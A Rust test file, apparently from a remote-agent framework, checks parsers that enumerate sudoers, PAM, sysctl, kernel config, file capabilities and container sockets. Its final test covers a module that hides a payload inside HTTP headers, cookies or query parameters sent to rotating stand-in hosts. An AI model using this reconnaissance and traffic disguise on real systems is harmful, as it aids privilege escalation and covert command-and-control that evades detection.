    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.file_cap_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.file_cap_enum", serde_json::json!({"max_items":8}))
        .await
        .expect("file_cap_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count <= 8.0, "count={count}");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[tokio::test]
async fn sudoers_enum_parsers_and_capability() {
    use crate::capability::sudoers::{
        finalize_sudoers_entries, parse_sudoers_text, strip_sudoers_comment,
    };

    assert_eq!(strip_sudoers_comment("root ALL=(ALL) ALL # trailing"), "root ALL=(ALL) ALL");
    assert_eq!(strip_sudoers_comment("#1000 ALL=(root) ALL"), "#1000 ALL=(root) ALL");
    assert_eq!(strip_sudoers_comment("# full comment"), "");
    assert_eq!(
        strip_sudoers_comment(r#"alice ALL=(ALL) /bin/echo "a # b""#),
        r#"alice ALL=(ALL) /bin/echo "a # b""#
    );

    let sample = "# sudoers sample\nDefaults env_reset\nDefaults:alice !requiretty\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart app, /bin/ls\n#1000 ALL=(root) NOEXEC: SETENV: /usr/bin/id\nCmnd_Alias PKG = /usr/bin/apt, /usr/bin/dpkg\nalice ALL=(deploy) NOPASSWD:NOEXEC: \\\n  /opt/app/run --flag\n@includedir /etc/sudoers.d\n#includedir /etc/sudoers.d\nbadline without equals\n";
    let entries = parse_sudoers_text(sample, "sudoers");
    assert_eq!(entries.len(), 9, "entries={entries:?}");
    assert_eq!(entries[0].kind, "default");
    assert_eq!(entries[0].subject, "");
    assert_eq!(entries[0].options, "env_reset");
    assert_eq!(entries[1].kind, "default");
    assert_eq!(entries[1].subject, ":alice");
    assert_eq!(entries[1].options, "!requiretty");
    assert_eq!(entries[2].kind, "rule");
    assert_eq!(entries[2].subject, "root");
    assert_eq!(entries[2].host, "ALL");
    assert_eq!(entries[2].runas, "ALL:ALL");
    assert_eq!(entries[2].command, "ALL");
    assert_eq!(entries[3].subject, "%sudo");
    assert_eq!(entries[3].runas, "ALL");
    assert_eq!(entries[3].options, "NOPASSWD:");
    assert_eq!(entries[3].command, "/usr/bin/systemctl restart app, /bin/ls");
    assert_eq!(entries[4].subject, "#1000");
    assert_eq!(entries[4].options, "NOEXEC: SETENV:");
    assert_eq!(entries[4].command, "/usr/bin/id");
    assert_eq!(entries[5].kind, "alias");
    assert_eq!(entries[5].subject, "PKG");
    assert_eq!(entries[5].command, "/usr/bin/apt, /usr/bin/dpkg");
    assert_eq!(entries[6].subject, "alice");
    assert_eq!(entries[6].runas, "deploy");
    assert_eq!(entries[6].options, "NOPASSWD: NOEXEC:");
    assert_eq!(entries[6].command, "/opt/app/run --flag");
    assert_eq!(entries[7].kind, "include");
    assert_eq!(entries[7].subject, "/etc/sudoers.d");
    assert_eq!(entries[8].kind, "include");
    assert_eq!(entries[8].subject, "/etc/sudoers.d");

    let root = entries[2].clone();
    let pct_sudo = entries[3].clone();
    let uid = entries[4].clone();
    let alice = entries[6].clone();
    let v = finalize_sudoers_entries(
        "linux",
        vec!["sudoers".into(), "sudoers_d".into(), "sudoers".into()],
        vec![alice.clone(), pct_sudo.clone(), uid.clone(), root.clone(), root.clone()],
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["sudoers", "sudoers_d"]));
    assert_eq!(v["entries"][0]["kind"], "rule");
    assert_eq!(v["entries"][0]["subject"], "#1000");
    assert_eq!(v["entries"][1]["subject"], "%sudo");
    assert_eq!(v["entries"][1]["command"], "/usr/bin/systemctl restart app, /bin/ls");
    let dedup = finalize_sudoers_entries(
        "linux",
        vec!["sudoers".into()],
        vec![root.clone(), root],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.sudoers_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.sudoers_enum", serde_json::json!({"max_items":8}))
        .await
        .expect("sudoers_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count <= 8.0, "count={count}");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[tokio::test]
async fn sysctl_enum_parsers_and_capability() {
    use crate::capability::sysctl::{
        finalize_sysctl_entries, parse_sysctl_conf, scan_proc_sys_root, SysctlEntry,
    };

    let conf = "# comment\nnet.ipv4.ip_forward = 1\nkernel.dmesg_restrict=1\n-net.ipv4.conf.all.rp_filter=2\nnet/ipv4/tcp_syncookies = 1\n; semi\nbadline\n";
    let parsed = parse_sysctl_conf(conf, "sysctl_conf");
    assert_eq!(parsed.len(), 4);
    assert_eq!(parsed[0].key, "net.ipv4.ip_forward");
    assert_eq!(parsed[0].value, "1");
    assert_eq!(parsed[0].source, "sysctl_conf");
    assert_eq!(parsed[1].key, "kernel.dmesg_restrict");
    assert_eq!(parsed[2].key, "net.ipv4.conf.all.rp_filter");
    assert_eq!(parsed[2].value, "2");
    assert_eq!(parsed[3].key, "net.ipv4.tcp_syncookies");

    let a = SysctlEntry {
        key: "kernel.hostname".into(),
        value: "wsl".into(),
        source: "proc_sys".into(),
    };
    let b = SysctlEntry {
        key: "net.ipv4.ip_forward".into(),
        value: "1".into(),
        source: "proc_sys".into(),
    };
    let c = SysctlEntry {
        key: "net.ipv4.ip_forward".into(),
        value: "1".into(),
        source: "sysctl_conf".into(),
    };
    let all = vec![c.clone(), b.clone(), a.clone(), a.clone()];
    let v = finalize_sysctl_entries(
        "linux",
        vec!["sysctl_conf".into(), "proc_sys".into(), "proc_sys".into()],
        all,
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["proc_sys", "sysctl_conf"]));
    assert_eq!(v["entries"][0]["key"], "kernel.hostname");
    assert_eq!(v["entries"][0]["source"], "proc_sys");
    assert_eq!(v["entries"][1]["key"], "net.ipv4.ip_forward");
    let dedup = finalize_sysctl_entries(
        "linux",
        vec!["proc_sys".into()],
        vec![a.clone(), a],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    let root = std::env::temp_dir().join(format!(
        "cs-sysctl-test-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0)
    ));
    let _ = std::fs::remove_dir_all(&root);
    std::fs::create_dir_all(root.join("kernel")).expect("mkdir kernel");
    std::fs::create_dir_all(root.join("net/ipv4")).expect("mkdir net/ipv4");
    std::fs::write(root.join("kernel/hostname"), "testhost\n").expect("write hostname");
    std::fs::write(root.join("kernel/empty"), "\n").expect("write empty");
    std::fs::write(root.join("net/ipv4/ip_forward"), "1\n").expect("write ip_forward");
    let scanned = scan_proc_sys_root(&root, 32);
    let _ = std::fs::remove_dir_all(&root);
    assert_eq!(scanned.len(), 2);
    assert_eq!(scanned[0].key, "kernel.hostname");
    assert_eq!(scanned[0].value, "testhost");
    assert_eq!(scanned[0].source, "proc_sys");
    assert_eq!(scanned[1].key, "net.ipv4.ip_forward");
    assert_eq!(scanned[1].value, "1");

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.sysctl_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.sysctl_enum", serde_json::json!({"max_items":8}))
        .await
        .expect("sysctl_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count <= 8.0, "count={count}");
        let has_source = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "proc_sys")
            }),
            _ => false,
        };
        assert!(has_source, "sysctl_enum sources missing proc_sys");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[tokio::test]
async fn pam_enum_parsers_and_capability() {
    use crate::capability::pam::{
        finalize_pam_rules, parse_pam_conf, parse_pam_service_file, PamRule,
    };

    let sshd = "# PAM config\nauth       required     pam_env.so\nauth       [success=1 default=ignore] pam_unix.so nullok try_first_pass\naccount    required     pam_unix.so\n-session    optional     pam_systemd.so\n@include common-auth\n";
    let rules = parse_pam_service_file("sshd", sshd, "pam_d");
    assert_eq!(rules.len(), 4);
    assert_eq!(rules[0].service, "sshd");
    assert_eq!(rules[0].rule_type, "auth");
    assert_eq!(rules[0].control, "required");
    assert_eq!(rules[0].module, "pam_env.so");
    assert_eq!(rules[0].args, "");
    assert_eq!(rules[0].source, "pam_d");
    assert_eq!(rules[1].control, "[success=1 default=ignore]");
    assert_eq!(rules[1].module, "pam_unix.so");
    assert_eq!(rules[1].args, "nullok try_first_pass");
    assert_eq!(rules[2].rule_type, "account");
    assert_eq!(rules[3].rule_type, "session");
    assert_eq!(rules[3].control, "optional");

    let conf = "ftp auth required pam_unix.so\nlogin session [success=ok] pam_systemd.so debug\n";
    let legacy = parse_pam_conf(conf, "pam_conf");
    assert_eq!(legacy.len(), 2);
    assert_eq!(legacy[0].service, "ftp");
    assert_eq!(legacy[0].rule_type, "auth");
    assert_eq!(legacy[1].service, "login");
    assert_eq!(legacy[1].control, "[success=ok]");
    assert_eq!(legacy[1].module, "pam_systemd.so");
    assert_eq!(legacy[1].args, "debug");

    let a = PamRule {
        service: "login".into(),
        rule_type: "auth".into(),
        control: "required".into(),
        module: "pam_unix.so".into(),
        args: "".into(),
        source: "pam_d".into(),
    };
    let b = PamRule {
        service: "sshd".into(),
        rule_type: "auth".into(),
        control: "required".into(),
        module: "pam_env.so".into(),
        args: "".into(),
        source: "pam_d".into(),
    };
    let c = PamRule {
        service: "ftp".into(),
        rule_type: "auth".into(),
        control: "required".into(),
        module: "pam_unix.so".into(),
        args: "".into(),
        source: "pam_conf".into(),
    };
    let v = finalize_pam_rules(
        "linux",
        vec!["pam_d".into(), "pam_conf".into(), "pam_d".into()],
        vec![a.clone(), b.clone(), c.clone(), a.clone()],
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["pam_conf", "pam_d"]));
    assert_eq!(v["rules"][0]["service"], "ftp");
    assert_eq!(v["rules"][0]["source"], "pam_conf");
    assert_eq!(v["rules"][1]["service"], "login");
    let dedup = finalize_pam_rules(
        "linux",
        vec!["pam_d".into()],
        vec![a.clone(), a],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.pam_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.pam_enum", serde_json::json!({"max_items":8}))
        .await
        .expect("pam_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count <= 8.0, "count={count}");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[tokio::test]
async fn kernel_config_enum_parsers_and_capability() {
    use crate::capability::kernel_config::{
        finalize_kernel_config_entries, parse_gzip_config, parse_kernel_config,
        KernelConfigEntry,
    };

    let sample = "#\n# Automatically generated file; DO NOT EDIT.\n#\nCONFIG_64BIT=y\nCONFIG_MODULES=y\n# CONFIG_STATIC_USERMODEHELPER is not set\nCONFIG_DEFAULT_HOSTNAME=\"(none)\"\nCONFIG_NR_CPUS=8192\nnot a config line\nCONFIG_EMPTY=\n";
    let entries = parse_kernel_config(sample, "boot_config");
    assert_eq!(entries.len(), 5);
    assert_eq!(entries[0].key, "CONFIG_64BIT");
    assert_eq!(entries[0].value, "y");
    assert_eq!(entries[0].source, "boot_config");
    assert_eq!(entries[1].key, "CONFIG_MODULES");
    assert_eq!(entries[2].key, "CONFIG_STATIC_USERMODEHELPER");
    assert_eq!(entries[2].value, "n");
    assert_eq!(entries[3].key, "CONFIG_DEFAULT_HOSTNAME");
    assert_eq!(entries[3].value, "\"(none)\"");
    assert_eq!(entries[4].key, "CONFIG_NR_CPUS");
    assert_eq!(entries[4].value, "8192");

    use flate2::write::GzEncoder;
    use flate2::Compression;
    use std::io::Write;
    let mut enc = GzEncoder::new(Vec::new(), Compression::default());
    enc.write_all(b"CONFIG_GZIP_TEST=y\n# CONFIG_GZIP_OFF is not set\n").expect("gzip write");
    let gz = enc.finish().expect("gzip finish");
    let gz_entries = parse_gzip_config(&gz, "proc_config_gz");
    assert_eq!(gz_entries.len(), 2);
    assert_eq!(gz_entries[0].key, "CONFIG_GZIP_TEST");
    assert_eq!(gz_entries[0].value, "y");
    assert_eq!(gz_entries[1].key, "CONFIG_GZIP_OFF");
    assert_eq!(gz_entries[1].value, "n");
    assert!(parse_gzip_config(b"not gzip", "proc_config_gz").is_empty());

    let a = KernelConfigEntry {
        key: "CONFIG_64BIT".into(),
        value: "y".into(),
        source: "boot_config".into(),
    };
    let b = KernelConfigEntry {
        key: "CONFIG_MODULES".into(),
        value: "y".into(),
        source: "boot_config".into(),
    };
    let c = KernelConfigEntry {
        key: "CONFIG_64BIT".into(),
        value: "y".into(),
        source: "proc_config_gz".into(),
    };
    let v = finalize_kernel_config_entries(
        "linux",
        vec!["proc_config_gz".into(), "boot_config".into(), "boot_config".into()],
        vec![c.clone(), b.clone(), a.clone(), a.clone()],
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["boot_config", "proc_config_gz"]));
    assert_eq!(v["entries"][0]["key"], "CONFIG_64BIT");
    assert_eq!(v["entries"][0]["source"], "boot_config");
    assert_eq!(v["entries"][1]["key"], "CONFIG_MODULES");
    let dedup = finalize_kernel_config_entries(
        "linux",
        vec!["boot_config".into()],
        vec![a.clone(), a],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.kernel_config_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.kernel_config_enum", serde_json::json!({"max_items":8}))
        .await
        .expect("kernel_config_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count <= 8.0, "count={count}");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[tokio::test]
async fn container_enum_parsers_and_capability() {
    use crate::capability::container::{
        detect_cgroup_runtimes, finalize_container_inventory, normalize_runtime_name,
        ContainerIndicator, RuntimeSocket,
    };

    let cgroup = "12:pids:/docker/abcdef\n0::/kubepods.slice/kubepods-burstable.slice\n5:memory:/libpod_parent\n";
    let runtimes = detect_cgroup_runtimes(cgroup);
    assert_eq!(runtimes, vec!["docker", "kubernetes", "podman"]);
    assert!(detect_cgroup_runtimes("0::/init.scope\n").is_empty());
    assert_eq!(normalize_runtime_name("Docker\n").as_deref(), Some("docker"));
    assert_eq!(normalize_runtime_name("lxc").as_deref(), Some("lxc"));
    assert_eq!(normalize_runtime_name("  "), None);

    let a = ContainerIndicator {
        source: "proc_cgroup".into(),
        path: "/proc/self/cgroup".into(),
        detail: "docker".into(),
    };
    let b = ContainerIndicator {
        source: "dockerenv".into(),
        path: "/.dockerenv".into(),
        detail: "docker".into(),
    };
    let c = ContainerIndicator {
        source: "systemd_container".into(),
        path: "/run/systemd/container".into(),
        detail: "podman".into(),
    };
    let sockets = vec![
        RuntimeSocket {
            runtime: "docker".into(),
            path: "/var/run/docker.sock".into(),
            exists: true,
        },
        RuntimeSocket {
            runtime: "containerd".into(),
            path: "/run/containerd/containerd.sock".into(),
            exists: false,
        },
        RuntimeSocket {
            runtime: "docker".into(),
            path: "/var/run/docker.sock".into(),
            exists: true,
        },
    ];
    let v = finalize_container_inventory(
        "linux",
        vec!["proc_cgroup".into(), "dockerenv".into(), "dockerenv".into()],
        vec![c.clone(), a.clone(), b.clone(), a.clone()],
        sockets.clone(),
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["containerized"], true);
    assert_eq!(v["sources"], serde_json::json!(["dockerenv", "proc_cgroup"]));
    assert_eq!(v["indicators"][0]["source"], "dockerenv");
    assert_eq!(v["indicators"][1]["source"], "proc_cgroup");
    assert_eq!(v["sockets"].as_array().map(|s| s.len()), Some(2));
    assert_eq!(v["sockets"][0]["runtime"], "containerd");
    assert_eq!(v["sockets"][0]["exists"], false);
    assert_eq!(v["sockets"][1]["runtime"], "docker");
    assert_eq!(v["sockets"][1]["exists"], true);

    let dedup = finalize_container_inventory(
        "linux",
        vec!["proc_cgroup".into()],
        vec![a.clone(), a],
        Vec::new(),
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);
    let empty = finalize_container_inventory("linux", Vec::new(), Vec::new(), sockets, 10);
    assert_eq!(empty["containerized"], false);
    assert_eq!(empty["count"], 0);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.container_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.container_enum", serde_json::json!({"max_items":8}))
        .await
        .expect("container_enum");
    if cfg!(target_os = "linux") {
        assert!(ext_bool(&st, "supported"));
        assert_eq!(ext_str(&st, "os"), "linux");
        let count = ext_num(&st, "count");
        assert!(count <= 8.0, "count={count}");
    } else {
        assert_eq!(ext_bool(&st, "supported"), false);
    }
}

#[test]
fn shaping_header_cookie_query_placements_and_random_routes() {
    let key = vec![0x31u8; 32];
    let now_ms = 1_800_000_000_000i64;
    let now_secs = 1_800_000_000i64;
    let secret = b"opaque carrier payload \x00\xff".to_vec();
    let raw = serde_json::json!({
        "hosts":["edge.example","alt.example"],"methods":["POST","GET"],"paths":["/sync","/events"],
        "route_mode":"random",
        "gate":{"token_in":"header","token_header":"X-Request-Trace","token_prefix":"tr-","window_sec":120},
        "upstream":{"placement":"header","encoding":"base64_std","extra_fields":{"app":"sync"}},
        "downstream":{"placement":"header","encoding":"hex","extra_fields":{"ok":true}},
        "chaff":{"min_bytes":4,"max_bytes":8}
    });
    let mut p = crate::shaping::parse_profile(serde_json::to_vec(&raw).unwrap().as_slice()).unwrap();
    assert_eq!(p.upstream.payload_field, "X-Cs-Data");
    assert_eq!(p.downstream.payload_field, "X-Cs-Reply");
    let mut methods = std::collections::BTreeSet::new();
    let mut paths = std::collections::BTreeSet::new();
    let mut hosts = std::collections::BTreeSet::new();
    for _ in 0..64 {
        let req = crate::shaping::encode_request(&p, &key, "listener", 2, &secret, now_ms).unwrap();
        methods.insert(req.method.clone());
        paths.insert(req.path.clone());
        hosts.insert(req.host.clone());
        assert!(req.body.is_empty());
        assert!(req.header.contains_key("X-Cs-Data"));
        assert_eq!(
            crate::shaping::decode_request(&p, &req.header, &req.query, &req.body).unwrap(),
            secret
        );
    }
    assert_eq!(methods.len(), 2);
    assert_eq!(paths.len(), 2);
    assert_eq!(hosts.len(), 2);
    let (status, headers, resp_body) = crate::shaping::encode_response(&p, &secret, now_secs).unwrap();
    assert_eq!(status, 200);
    assert!(resp_body.is_empty());
    assert!(headers.contains_key("X-Cs-Reply"));
    assert_eq!(
        crate::shaping::decode_response(&p, &headers, &resp_body).unwrap(),
        secret
    );

    // Cookie placement upstream/downstream.
    p.route_mode.clear();
    p.upstream = crate::shaping::UpstreamSpec {
        placement: "cookie".into(),
        encoding: "base64url_nopad".into(),
        ..Default::default()
    };
    p.downstream = crate::shaping::DownstreamSpec {
        placement: "cookie".into(),
        encoding: "hex".into(),
        ..Default::default()
    };
    p.normalize().unwrap();
    let req = crate::shaping::encode_request(&p, &key, "listener", 2, &secret, now_ms).unwrap();
    assert!(req.header.contains_key("Cookie"));
    assert!(req.body.is_empty());
    assert_eq!(
        crate::shaping::decode_request(&p, &req.header, &req.query, &req.body).unwrap(),
        secret
    );
    let (_, cookies, cookie_body) = crate::shaping::encode_response(&p, &secret, now_secs).unwrap();
    assert!(cookies.contains_key("Set-Cookie"));
    assert!(cookie_body.is_empty());
    assert_eq!(
        crate::shaping::decode_response(&p, &cookies, &cookie_body).unwrap(),
        secret
    );

    // Query placement upstream with query gate token, JSON downstream.
    p.gate.token_in = "query".into();
    p.gate.token_param = "trace".into();
    p.upstream = crate::shaping::UpstreamSpec {
        placement: "query".into(),
        encoding: "base64_std".into(),
        payload_field: "p".into(),
        ..Default::default()
    };
    p.downstream = crate::shaping::DownstreamSpec {
        placement: "json".into(),
        encoding: "base64url_nopad".into(),
        ..Default::default()
    };
    p.normalize().unwrap();
    let req = crate::shaping::encode_request(&p, &key, "listener", 2, &secret, now_ms).unwrap();
    let params: std::collections::BTreeMap<String, String> = url::form_urlencoded::parse(req.query.as_bytes())
        .map(|(k, v)| (k.into_owned(), v.into_owned()))
        .collect();
    assert!(params.contains_key("p") && params.contains_key("trace"));
    assert!(req.body.is_empty());
    assert_eq!(
        crate::shaping::decode_request(&p, &req.header, &req.query, &req.body).unwrap(),
        secret
    );

    // Validation: placement/collision errors.
    for bad in [
        r#"{"hosts":["h"],"paths":["/x"],"route_mode":"rotate"}"#,
        r#"{"hosts":["h"],"paths":["/x"],"downstream":{"placement":"query"}}"#,
        r#"{"hosts":["h"],"paths":["/x"],"upstream":{"placement":"header","payload_field":"Content-Type"}}"#,
        r#"{"hosts":["h"],"paths":["/x"],"upstream":{"placement":"cookie","payload_field":"bad name"}}"#,
        r#"{"hosts":["h"],"paths":["/x"],"gate":{"token_in":"query","token_param":"trace"},"upstream":{"placement":"query","payload_field":"trace"}}"#,
        r#"{"hosts":["h"],"paths":["/x"],"downstream":{"placement":"header","payload_field":"X-Dup","headers":{"x-dup":"v"}}}"#,
        r#"{"hosts":["h"],"paths":["/x"],"downstream":{"placement":"cookie","headers":{"Set-Cookie":"x=y"}}}"#,
    ] {
        assert!(crate::shaping::parse_profile(bad.as_bytes()).is_err(), "invalid profile accepted: {bad}");
    }
}
